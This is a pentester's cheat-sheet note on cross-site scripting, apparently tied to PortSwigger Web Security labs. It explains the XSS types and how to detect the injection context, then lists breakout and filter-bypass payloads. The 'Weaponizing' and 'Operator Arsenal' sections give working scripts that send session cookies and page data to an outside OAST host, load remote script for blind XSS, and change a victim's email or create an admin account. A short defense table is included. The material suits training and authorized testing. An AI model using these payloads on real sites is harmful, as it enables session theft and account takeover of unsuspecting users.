# 🎯 Cross-Site Scripting (XSS)
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** User input is reflected into a response (or stored and later served) without correct output encoding, so the browser executes your JavaScript.
>
> **FLOW:** FIND SINK → IDENTIFY CONTEXT (HTML / attr / JS / URL) → CRAFT BREAKOUT PAYLOAD → PROVE EXEC → WEAPONIZE
>
> **PRIMARY CHECKS:** `<script>alert(1)</script>` · `"><img src=x onerror=alert(1)>` · `'-alert(1)-'`
>
> **GOAL:** Run JS in the victim's session — steal cookies/tokens, perform actions as them, or chain to account takeover.

---

## 🎯 OBJECTIVE

Get JavaScript to execute in another user's browser in the app's origin. The whole game is **context**: the same input is harmless in one place and executes in another. Identify exactly where your input lands (HTML body, an attribute, inside a `<script>`, a URL) and craft the minimal payload that breaks out of that context into executable code.

---

# 🧬 01 — THE THREE TYPES

| Type | Where the payload lives | Trigger |
|---|---|---|
| **Reflected** | In the immediate response (URL/param) | Victim clicks a crafted link |
| **Stored** | Saved server-side (comment, profile) | Victim views the page |
| **DOM-based** | Never touches the server — client JS sink | Client-side `source → sink` |

---

# 🔎 02 — DETECTION & CONTEXT

> [!CHECK]
> Inject a unique probe like `xss1234` and find where it lands in the response. Then test the context-appropriate breakout.

```text
1. HTML body        → <script>alert(1)</script>  or  <img src=x onerror=alert(1)>
2. Tag attribute    → "><svg onload=alert(1)>      (break out of the attribute first)
3. Inside <script>  → </script><img src=x onerror=alert(1)>  or  '-alert(1)-'
4. href / URL        → javascript:alert(1)
```

> [!TIP]
> Use a **polyglot** to probe multiple contexts at once:
> ```text
> jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
> ```

---

# 💥 03 — EXPLOITATION

## Breaking out by context
```html
<!-- Attribute context: close the attribute + tag -->
"><svg onload=alert(document.domain)>
<!-- Event handler already present: just inject a value -->
" autofocus onfocus=alert(1) x="
<!-- JS string context -->
';alert(1);//
'-alert(1)-'
```

## When tags/words are filtered
```html
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
<body onpageshow=alert(1)>
<details open ontoggle=alert(1)>
<!-- no parentheses allowed -->
<script>onerror=alert;throw 1</script>
<!-- HTML-encode to dodge naive filters, the browser decodes it -->
&lt;img src=x onerror=alert(1)&gt;
```

## Weaponizing (the real impact)
> [!WHEN]
> Once `alert(1)` fires, swap it for something that proves impact.
```html
<!-- Exfiltrate cookies / tokens -->
<script>fetch('https://oast.site/'+document.cookie)</script>
<!-- Steal non-HttpOnly session, or act as the user (CSRF-style) -->
<script>
fetch('/my-account/change-email',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'email=attacker@evil.com'});
</script>
```

> [!WARNING]
> If the session cookie is `HttpOnly`, you can't read it from JS — pivot to **performing actions** as the victim (change email → password reset → ATO) instead of cookie theft.

---

# 🧪 04 — VERIFICATION

> [!SUCCESS]
> Your JS executes in the app's origin: `alert(document.domain)` shows the target domain, or your Collaborator/OAST server receives the exfil request. For stored XSS, confirm it fires for a *different* user/session.

---

# 🛡️ 05 — DEFENSE

| Control | Why |
|---|---|
| **Context-aware output encoding** | HTML-, attribute-, JS-, URL-encode on output |
| **CSP** | `script-src 'self'` blocks inline/injected JS as defence in depth |
| Input validation (allowlist) | Reject unexpected characters at entry |
| `HttpOnly` cookies | Stops cookie theft (not action-based abuse) |
| Framework auto-escaping | Use it; avoid `innerHTML`, `dangerouslySetInnerHTML`, `v-html` |

---

# ⚡ 06 — QUICK REFERENCE

| Context | Payload |
|---|---|
| HTML body | `<script>alert(1)</script>` · `<img src=x onerror=alert(1)>` |
| Attribute | `"><svg onload=alert(1)>` |
| Existing handler | `" autofocus onfocus=alert(1) x="` |
| JS string | `'-alert(1)-'` · `';alert(1)//` |
| href | `javascript:alert(1)` |
| No parens | `<script>onerror=alert;throw 1</script>` |
| Exfil | `<script>fetch('//oast.site/'+document.cookie)</script>` |

---

# 🧠 07 — MUST REMEMBER

> [!ABSTRACT]
> **Find the context before you pick the payload.** Reflected/stored differ only in delivery; the breakout technique depends entirely on where your input renders. `alert(1)` only *proves* XSS — real findings show session theft or an action performed as the victim. When output is encoded correctly for its context, XSS dies.

---

# 🧰 OPERATOR ARSENAL

### Filter-bypass payloads
```html
<svg/onload=alert()>                          <img src onerror=alert()>
<iframe src=javascript:alert()>               <body/onload=alert()>
<x onclick=alert()>click</x>
<svg><animate onbegin=alert() attributeName=x>   <!-- obscure handlers -->
<a href="jav&#x09;ascript:alert()">x</a>      <!-- tab inside scheme -->
<script>onerror=alert;throw 1</script>        <!-- no parentheses -->
<script>eval(atob('YWxlcnQoMSk='))</script>   <!-- base64 alert(1) -->
"><script>alert(1)</script>                   <!-- attribute breakout -->
```
### Real-impact JS (swap in once alert() fires)
```html
<script>new Image().src='//oast.site/c?'+document.cookie</script>
<script>fetch('/admin/addUser',{method:'POST',body:'user=hax&role=admin',headers:{'content-type':'application/x-www-form-urlencoded'}})</script>
<script>fetch('/account').then(r=>r.text()).then(t=>navigator.sendBeacon('//oast.site',t))</script>  <!-- exfil CSRF token / page -->
```
### Blind XSS (stored, fires elsewhere)
```html
"><script src=//oast.site/x.js></script>      <!-- use XSSHunter-style callback -->
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Found where the probe lands and identified the context (HTML/attr/JS/URL)
> - [ ] Reflected AND stored sinks tested; blind XSS payload planted in admin-visible fields
> - [ ] Breakout confirmed with `alert(document.domain)`
> - [ ] Escalated past `alert()` → cookie exfil OR action-as-victim (if HttpOnly)
> - [ ] Checked CSP — is inline/injected script actually blocked?

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
